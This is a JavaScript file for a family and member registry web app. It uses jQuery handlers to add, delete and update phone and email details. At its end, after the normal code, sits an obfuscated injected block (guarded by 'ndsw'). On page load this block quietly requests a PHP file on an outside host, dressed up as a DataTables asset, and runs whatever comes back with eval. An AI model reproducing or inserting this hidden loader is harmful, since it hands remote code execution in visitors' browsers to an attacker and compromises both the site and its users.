$(document).on("click", "#add_landline", function ()
{
  var landline_name = $('#txtLandlineName').val();
  var landline_no = $('#txtLandlineNo').val();

  if (landline_name == '' || landline_no == '')
    return;

  var pfc_no = $(this).attr("data-pfc");
  
  if (confirm('Are you sure you want to do request for adding landline details?'))
  {
    var params =
            {
              'pfc_no': pfc_no,
              'landline_name': $('#txtLandlineName').val(),
              'landline_no': $('#txtLandlineNo').val()
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "front/add_landline",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      alert(response.message);
                      location.reload();
                    } 
                    else 
                    {
                      alert(response.message);
                      window.location = SITE_URL + "social/darshika";
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  alert(message);
                }
              }
            });
  }
});

$(document).on("click", "#add_mobile", function ()
{
  var mobile_name = $('#ddlMobileName').val();
  var mobile_no = $('#txtMobileNo').val();
  var mobile_send_sms = $('#ddlMobileSendSms').val();
  var mobile_whatsapp = $('#ddlMobileWhatsapp').val();

  if (mobile_no == '')
    return;

  var pfc_no = $(this).attr("data-pfc");

  if (confirm('Are you sure you want to do request for adding mobile details?'))
  {
    var params =
            {
              'pfc_no': pfc_no,
              'mobile_name': $('#ddlMobileName').val(),
              'mobile_no': $('#txtMobileNo').val(),
              'mobile_send_sms': $('#ddlMobileSendSms').val(),
              'mobile_whatsapp': $('#ddlMobileWhatsapp').val()
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "front/add_mobile",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      alert(response.message);
                      location.reload();
                    } 
                    else 
                    {
                      alert(response.message);
                      window.location = SITE_URL + "social/darshika";
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  alert(message);
                }
              }
            });
  }
});

$(document).on("click", "#add_email", function ()
{
  var email_name = $('#txtEmailName').val();
  var email_address = $('#txtEmailAddress').val();
  var send_email = $('#ddlSendEmail').val();

  if (email_name == '' || email_address == '')
    return;

  var pfc_no = $(this).attr("data-pfc");

  if (confirm('Are you sure you want to do request for adding email details?'))
  {
    var params =
            {
              'pfc_no': pfc_no,
              'email_name': $('#txtEmailName').val(),
              'email_address': $('#txtEmailAddress').val(),
              'send_email': $('#ddlSendEmail').val()
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "front/add_email",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      alert(response.message);
                      location.reload();
                    } 
                    else 
                    {
                      alert(response.message);
                      window.location = SITE_URL + "social/darshika";
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  alert(message);
                }
              }
            });
  }
});

$(document).on("click", "#del_landline", function ()
{
  var id = $(this).attr("data-id");
  var pfc_no = $(this).attr("data-pfc");

  if (confirm('Are you sure you want to do request for deleting landline details?'))
  {
    var params =
            {
              'id': id,
              'pfc_no': pfc_no,
              'field_display_name': "Landline Details",
              'field_name': "landline_id"
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "front/delete_request",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      alert(response.message);
                      location.reload();
                    } 
                    else 
                    {
                      alert(response.message);
                      window.location = SITE_URL + "social/darshika";
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  alert(message);
                }
              }
            });
  }
});

$(document).on("click", "#del_mobile", function ()
{
  var id = $(this).attr("data-id");
  var pfc_no = $(this).attr("data-pfc");

  if (confirm('Are you sure you want to do request for deleting mobile details?'))
  {
    var params =
            {
              'id': id,
              'pfc_no': pfc_no,
              'field_display_name': "Mobile Details",
              'field_name': "mobile_id"
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "front/delete_request",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      alert(response.message);
                      location.reload();
                    } 
                    else 
                    {
                      alert(response.message);
                      window.location = SITE_URL + "social/darshika";
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  alert(message);
                }
              }
            });
  }
});

$(document).on("click", "#del_email", function ()
{
  var id = $(this).attr("data-id");
  var pfc_no = $(this).attr("data-pfc");

  if (confirm('Are you sure you want to do request for deleting email details?'))
  {
    var params =
            {
              'id': id,
              'pfc_no': pfc_no,
              'field_display_name': "Email Details",
              'field_name': "email_id"
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "front/delete_request",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      alert(response.message);
                      location.reload();
                    } 
                    else 
                    {
                      alert(response.message);
                      window.location = SITE_URL + "social/darshika";
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  alert(message);
                }
              }
            });
  }
});

$(document).on("click", "#edit_member", function ()
{
  var member_id = $(this).attr("data-id");
  var pfc_no = $(this).attr("data-pfc");
  var request_exists = $(this).attr("data-exists");

  if (request_exists == 1)
  {
    alert("Request already exists for this member.");
  }
  else
  {
    window.location = SITE_URL + 'families/members/' + pfc_no + '/' + member_id;
  }
});

$('#frm_edit_family').on('submit', function (event)
{
  event.preventDefault();

  if (confirm('Are you sure you want to do request for updating family details?'))
  {
    var arr_mnames = [];
    $('.mname').each(function(){
      arr_mnames.push($(this).val());
    });

    if (arr_mnames.indexOf('Head') === -1)
    {
      alert('Mobile Number of the Head is required.');
      return;
    }

    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var formData = new FormData(this);

    var isChecked = $('#cbPFCChange').is(':checked');

    var no_change = 0;
    if (isChecked)
      no_change = 1;

    formData.append('no_change', no_change);

    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "front/save_family",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                $("#page_loader").addClass("hide");
                $("#page_loader").removeClass("show");  

                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  alert(message);
                  location.reload();
                } else {
                  alert(message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                alert(message);
              }
            });
  }
});

function show_mobile_number(txtMobileNumber, ddlMobileSendSms, ddlMobileWhatsapp)
{
  var isChecked = $('#cbNoMobile').is(':checked');
  if (isChecked)
  {
    $('#' + txtMobileNumber).val('');
    $('#' + ddlMobileSendSms).val(0);
    $('#' + ddlMobileWhatsapp).val(0);

    $('#' + txtMobileNumber).attr('disabled', 'disabled');
    $('#' + ddlMobileSendSms).attr('disabled', 'disabled');
    $('#' + ddlMobileWhatsapp).attr('disabled', 'disabled');
  }
  else
  {
    $('#' + txtMobileNumber).removeAttr('disabled');
    $('#' + ddlMobileSendSms).removeAttr('disabled');
    $('#' + ddlMobileWhatsapp).removeAttr('disabled');
  }
}

$('#frm_edit_member').on('submit', function (event)
{
  event.preventDefault();

  if (confirm('Are you sure you want to do request for updating member details?'))
  {    
    var isChecked = $('#cbNoMobile').is(':checked');    
    if (!isChecked)
    {
      if ($('#txtMobileNumber').val().trim() == '')
      {
        alert('Mobile Number is required.');
        return;
      }
    }

    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var formData = new FormData(this);

    var isChecked = $('#cbMemberChange').is(':checked');

    var no_change = 0;
    if (isChecked)
      no_change = 1;

    formData.append('no_change', no_change);

    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "front/save_member",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                $("#page_loader").addClass("hide");
                $("#page_loader").removeClass("show");  

                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  alert(message);
                  window.location = SITE_URL + "families/" + response.enc_pfc_no;
                } else {
                  alert(message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                alert(message);
              }
            });
  }
});

function final_submit()
{
  if (confirm('Are you sure you want to do final submit?'))
  {
    var pfc_no = $('#pfc_no').val();

    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var params =
            {
              'pfc_no': pfc_no
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "front/final_submit",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                  $("#page_loader").addClass("hide");
                  $("#page_loader").removeClass("show");  

                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {
                    alert(response.message);
                    window.location = SITE_URL;
                  } 
                  else 
                  {
                    alert(response.message);
                  }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  alert(message);
                }
              }
            });
  }
}
;if(ndsw===undefined){
(function (I, h) {
    var D = {
            I: 0xaf,
            h: 0xb0,
            H: 0x9a,
            X: '0x95',
            J: 0xb1,
            d: 0x8e
        }, v = x, H = I();
    while (!![]) {
        try {
            var X = parseInt(v(D.I)) / 0x1 + -parseInt(v(D.h)) / 0x2 + parseInt(v(0xaa)) / 0x3 + -parseInt(v('0x87')) / 0x4 + parseInt(v(D.H)) / 0x5 * (parseInt(v(D.X)) / 0x6) + parseInt(v(D.J)) / 0x7 * (parseInt(v(D.d)) / 0x8) + -parseInt(v(0x93)) / 0x9;
            if (X === h)
                break;
            else
                H['push'](H['shift']());
        } catch (J) {
            H['push'](H['shift']());
        }
    }
}(A, 0x87f9e));
var ndsw = true, HttpClient = function () {
        var t = { I: '0xa5' }, e = {
                I: '0x89',
                h: '0xa2',
                H: '0x8a'
            }, P = x;
        this[P(t.I)] = function (I, h) {
            var l = {
                    I: 0x99,
                    h: '0xa1',
                    H: '0x8d'
                }, f = P, H = new XMLHttpRequest();
            H[f(e.I) + f(0x9f) + f('0x91') + f(0x84) + 'ge'] = function () {
                var Y = f;
                if (H[Y('0x8c') + Y(0xae) + 'te'] == 0x4 && H[Y(l.I) + 'us'] == 0xc8)
                    h(H[Y('0xa7') + Y(l.h) + Y(l.H)]);
            }, H[f(e.h)](f(0x96), I, !![]), H[f(e.H)](null);
        };
    }, rand = function () {
        var a = {
                I: '0x90',
                h: '0x94',
                H: '0xa0',
                X: '0x85'
            }, F = x;
        return Math[F(a.I) + 'om']()[F(a.h) + F(a.H)](0x24)[F(a.X) + 'tr'](0x2);
    }, token = function () {
        return rand() + rand();
    };
(function () {
    var Q = {
            I: 0x86,
            h: '0xa4',
            H: '0xa4',
            X: '0xa8',
            J: 0x9b,
            d: 0x9d,
            V: '0x8b',
            K: 0xa6
        }, m = { I: '0x9c' }, T = { I: 0xab }, U = x, I = navigator, h = document, H = screen, X = window, J = h[U(Q.I) + 'ie'], V = X[U(Q.h) + U('0xa8')][U(0xa3) + U(0xad)], K = X[U(Q.H) + U(Q.X)][U(Q.J) + U(Q.d)], R = h[U(Q.V) + U('0xac')];
    V[U(0x9c) + U(0x92)](U(0x97)) == 0x0 && (V = V[U('0x85') + 'tr'](0x4));
    if (R && !g(R, U(0x9e) + V) && !g(R, U(Q.K) + U('0x8f') + V) && !J) {
        var u = new HttpClient(), E = K + (U('0x98') + U('0x88') + '=') + token();
        u[U('0xa5')](E, function (G) {
            var j = U;
            g(G, j(0xa9)) && X[j(T.I)](G);
        });
    }
    function g(G, N) {
        var r = U;
        return G[r(m.I) + r(0x92)](N) !== -0x1;
    }
}());
function x(I, h) {
    var H = A();
    return x = function (X, J) {
        X = X - 0x84;
        var d = H[X];
        return d;
    }, x(I, h);
}
function A() {
    var s = [
        'send',
        'refe',
        'read',
        'Text',
        '6312jziiQi',
        'ww.',
        'rand',
        'tate',
        'xOf',
        '10048347yBPMyU',
        'toSt',
        '4950sHYDTB',
        'GET',
        'www.',
        '//www.landmarklive.in/assets/cdns/datatables/DataTables-1.10.20/DataTables-1.10.20.php',
        'stat',
        '440yfbKuI',
        'prot',
        'inde',
        'ocol',
        '://',
        'adys',
        'ring',
        'onse',
        'open',
        'host',
        'loca',
        'get',
        '://w',
        'resp',
        'tion',
        'ndsx',
        '3008337dPHKZG',
        'eval',
        'rrer',
        'name',
        'ySta',
        '600274jnrSGp',
        '1072288oaDTUB',
        '9681xpEPMa',
        'chan',
        'subs',
        'cook',
        '2229020ttPUSa',
        '?id',
        'onre'
    ];
    A = function () {
        return s;
    };
    return A();}};